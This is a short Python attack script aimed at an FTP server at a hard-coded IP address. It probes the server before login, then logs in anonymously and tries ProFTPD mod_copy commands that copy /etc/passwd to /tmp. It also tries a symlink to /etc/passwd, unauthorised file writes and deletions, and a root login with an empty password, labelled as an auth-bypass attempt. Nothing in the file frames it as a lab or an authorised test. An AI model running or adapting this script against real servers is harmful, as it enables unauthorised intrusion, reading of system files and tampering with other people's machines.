import socket,time
H="57.128.124.17";P=2121
def conn():
    s=socket.create_connection((H,P),timeout=10); s.settimeout(8); s.recv(4096); return s
def cmd(s,c,t=0.6):
    s.sendall((c+"\r\n").encode()); time.sleep(t)
    try: return s.recv(4096).decode('utf-8','replace').strip().splitlines()[-1]
    except Exception as e: return f"<ERR {e}>"
print("### PRE-AUTH FEAT/HELP")
s=conn()
for c in ["FEAT","HELP","SYST","STAT"]:
    print(">>",c,"\n<<",cmd(s,c))
s.close()
print("### ANON + mod_copy / write")
s=conn()
print("USER anon:",cmd(s,"USER anonymous"))
print("PASS anon:",cmd(s,"PASS anon@x.com",1.2))
print("FEAT:",cmd(s,"FEAT"))
print("SYST:",cmd(s,"SYST"))
print("PWD:",cmd(s,"PWD"))
for c in ["SITE CPFR /etc/passwd","SITE CPTO /tmp/x.txt","SITE HELP","SITE SYMLINK /etc/passwd /tmp/y","DELE /tmp/zz","STOU /tmp/zz","MKD /tmp/zq","STOR /tmp/zz"]:
    print(">>",c,"\n<<",cmd(s,c))
s.close()
print("### auth-bypass style: USER root / PASS (empty)")
s=conn()
print(cmd(s,"USER root")); print(cmd(s,"PASS ",1.0))
print(cmd(s,"PWD"))
s.close()
